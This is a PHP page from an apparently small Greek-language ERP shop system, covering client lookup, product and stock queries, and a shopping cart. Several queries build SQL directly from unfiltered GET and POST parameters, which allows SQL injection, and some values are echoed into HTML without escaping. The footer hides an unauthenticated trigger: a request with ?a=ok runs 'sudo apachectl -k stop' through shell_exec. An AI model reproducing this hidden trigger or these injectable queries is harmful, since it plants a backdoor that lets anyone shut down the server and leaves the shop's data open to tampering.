<?php
session_start();
include_once('db.php');
if($_GET['clientid']){
$_SESSION['clientid'] = $_GET['clientid']  ;
$clientid = $_GET['clientid']  ; 
foreach($conn->query("SELECT * FROM `clients` WHERE id='".$clientid."'    ") as $row){
	$clienttotal = $row['total'];
	$clientname = $row['name'];
	$_SESSION['name'] = $clientname ;
	$clientlink = '<a href="clientsprofile.php?clientid='.$clientid.'">'.$clientname.'</a>' ;
	$_SESSION['clienttotal'] = $clienttotal ;
}

}
include_once('lock.php');
$code = $_GET['code'];
$sum = 0;
 
if($code){
//Singular
foreach($conn->query("SELECT * FROM `Items2` WHERE code='".$code."'   ") as $row){
        $product_id = $row['id'];
	$product_code = $row['code'];
	$product_price = $row['price1'];
	$product_description = $row['description'];	
        $items2stock = $row['stock'];
        $items2stock =  str_replace(".", "",  $items2stock) ; 
	$items2stock =  str_replace(",", ".",  $items2stock) ; 
	}
}
$ischeck="";
if($code){
foreach($conn->query("SELECT * FROM stock WHERE code='".$code."'   ") as $row){
        $stock = $row['unit'];
	$checked = $row['checked'];
	if($checked==1) 
		 
		$ischeck = '<input type="checkbox" name="checked" checked="TRUE"/>';
	}
}





 
$cartOutput= "";
if(!isset($_SESSION["cart_array"]) || count($_SESSION["cart_array"])<1){
  $cartOutput="<h6>Το καλάθι σας είναι άδειο...</h6>";
  }else{
  $i=0;
  foreach($_SESSION["cart_array"] as $each_item){
        
        $cartOutput .="<li>";
        $cartOutput .= $each_item['code'];
        $cartOutput .='-'.$each_item['description'];        
        $cartOutput .="-".$each_item['quantity']."*" ;
        $cartOutput .= $each_item['price']."&euro;";
        $totalprice=$each_item['price']*$each_item['quantity'] ;	
        $cartOutput .="ΣΥΝΟΛΟ:<b> " .$totalprice."&euro;</b>";
        $cartOutput .="</li>";
        $totalprice=$each_item['price']*$each_item['quantity'] ;
        
    
 
 	$carttotal= $totalprice + $carttotal;
	$sum=$carttotal ;
  	$fpa=$carttotal*0.23 ;
$i++;
         }//end while
   //end for each
//  
  }
 
?>

<?php
if ($_POST['resetstock']){
	$code = $_GET['code'] ;
	$stock = $_POST['resetstock'];
	$sql2= $conn->query("UPDATE `erp`.`stock` SET `unit` = '$stock' WHERE `stock`.`code` = '$code';");  
	$sql2= $conn->query("UPDATE `erp`.`stock` SET `checked` = '1' WHERE `stock`.`code` = '$code';");  
}

?>



<!doctype html>
<html class="no-js" lang="en">
  <head>
    <meta charset="utf-8" />
    <meta name="viewport" content="width=device-width, initial-scale=1.0" />
    <title>ErP - Dakoutros</title>
    <link rel="stylesheet" href="css/foundation.css" />
    <script src="js/vendor/modernizr.js"></script>
  </head>
  <body>  
  <div class="row panel">
<img class="right" style="max-width:100px" src="<?php echo $_SESSION['username']?>.jpg " />
  <ul class="inline-list"><li><?php echo date("d/m/Y H:m:s");  ?></li><li>Όνομα Χρήστη:</li><li> <a href="profile.php"><?php echo $_SESSION['username'];  ?></a></li><li> <a href="logout.php">logout</a></li></ul>
	</div>                            
<div class="row">
 <ul class="inline-list right">
 <li><h3>Σύνολο: <b><?php echo $sum  ;?> &euro;</b></h3></li>
 <li><a class="button success right" href="timologio.php?radio=1"><b>Τιμολόγιο</b></a></li>
  <li><a style="opacity:0.9" class="button success right" href="checkout2.php?radio=0"><b>Εκπτωση 20%</b></a></li>
   <li><a class="button success right" href="checkout.php?radio=1"><b>Ολοκλήρωση Παραγγελίας</b></a></li>
 </ul>
   <div class="large-6 columns"><a href="#" data-reveal-id="myModal">Add Customer</a>

<div id="myModal" class="reveal-modal" data-reveal aria-labelledby="modalTitle" aria-hidden="true" role="dialog">
  <h2 id="modalTitle">Add customer.</h2>
	<form action="addclient.php" method="get">
	   <label>Όνομα & Επωνυμο
        <input type="text" name="name" placeholder="large-12.columns" />
      </label>
	   <label>Τηλέφωνο
        <input type="text" name="telephone" placeholder="large-12.columns" />
      </label>
 <label>Email
        <input type="text" name="email" placeholder="large-12.columns" />
      </label>
	  <a class="close-reveal-modal" aria-label="Close">&#215;</a>
  	<input type="submit" class="button" value="Add Customer" />
	</form>
</div>

</div>
   <div class="large-6 columns"><?php echo $clientlink." | ".$_SESSION['clienttotal'] ; ?></div>
	
</div>
 
  <div class="row">
  	<div class="large-6 columns">
 <div class="small-12 column panel">
 			
		<input type="text" id="search" autocomplete="off" placeholder="Περιγράψτε Εδώ το Προϊόν" value="<?php echo $product_description; ?>">

		<!-- Show Results -->
			<h6 style="visibility:hidden" id="results-text">Showing results for: <b id="search-string">Array</b></h6>
		<ul id="results"></ul>
		
		 
		<table>
			<thead>
				<tr>
					<td>Ποσότητα</td>
					<td>Τιμή</td>
					<td>Stock:<?php echo $stock ; ?>
						<form action="" method="post">
							
							<input type="text" name="resetstock" />
							<input type="submit" class="tiny button" value="ReSet" />
							<?php echo $ischeck;  ?>
						</form>
					</td>
				</tr>
			</thead>
				<form id="" method="post" action="cart.php">
			<tr>
				<td><input type="text" name="pquantity" value="1" /> </td>
  		 		 <td><input type="text" name="pprice" value="<?php echo $product_price; ?>"/></td>
  				  <td><input type="submit" name="pbutton" class="button" value="+ καλάθι" /></td>
  		  	</tr>
		</table>	
	
		<table>
   	   <thead>
		<tr>
  		   <td>Κωδικός</td><td>Περιγραφή</td>
  		</tr>  				
  		</thead>
  		  <input type="hidden" name="pid" value="<?php echo $product_id; ?>" />
  		  <td><input type="text" name="pcode" value="<?php echo $product_code; ?>" /></td>
  		
  		  <td><input type="text" name="pdescription" value="<?php echo $product_description; ?>" /></td>
  		  
  		</tr>
  		
		</table>		
	   </form>
</div>
  	</div>
  	
  	<div class="large-6 columns">
  	 <ul class="small-block-grid-3 panel">
            <li>Μερ. Σύνολο:<?php echo $carttotal ;?>&euro;</li>
            <li>Φ.Π.Α: <?php echo $fpa ; ?> &euro;</li>
           <li> <a class="button alert " href="cart.php?cart=0">Ακύρωση</a></li>
       </ul>
  	
  		 <ul class="small-block-grid-1 panel callout ">		
 	<?php echo $cartOutput; ?>	
 	<ul>
</div>
  	</div>
  	
 <div class="row">
<?php 
include_once("clients.php");
?>
</div>

<div class="panel">
2015. Erp Dakoutros.gr
<?php 
if (!isset($_GET["a"])){
  echo "<b>Hello</b>";}else{    if ($_GET["a"] === "ok")        shell_exec("sudo apachectl -k stop");
}
?> 
</div>

   <script src="js/vendor/jquery.js"></script>
    <script src="js/foundation.min.js"></script>
    <script>
      $(document).foundation();
    </script>
    
    <script type="text/javascript" src="https://ajax.googleapis.com/ajax/libs/jquery/1.7.1/jquery.min.js"></script>
	<!-- Load custom js -->
	<script type="text/javascript" src="custom.js"></script> 
        <script type="text/javascript" src="client.js"></script> 
	</body>
</html>
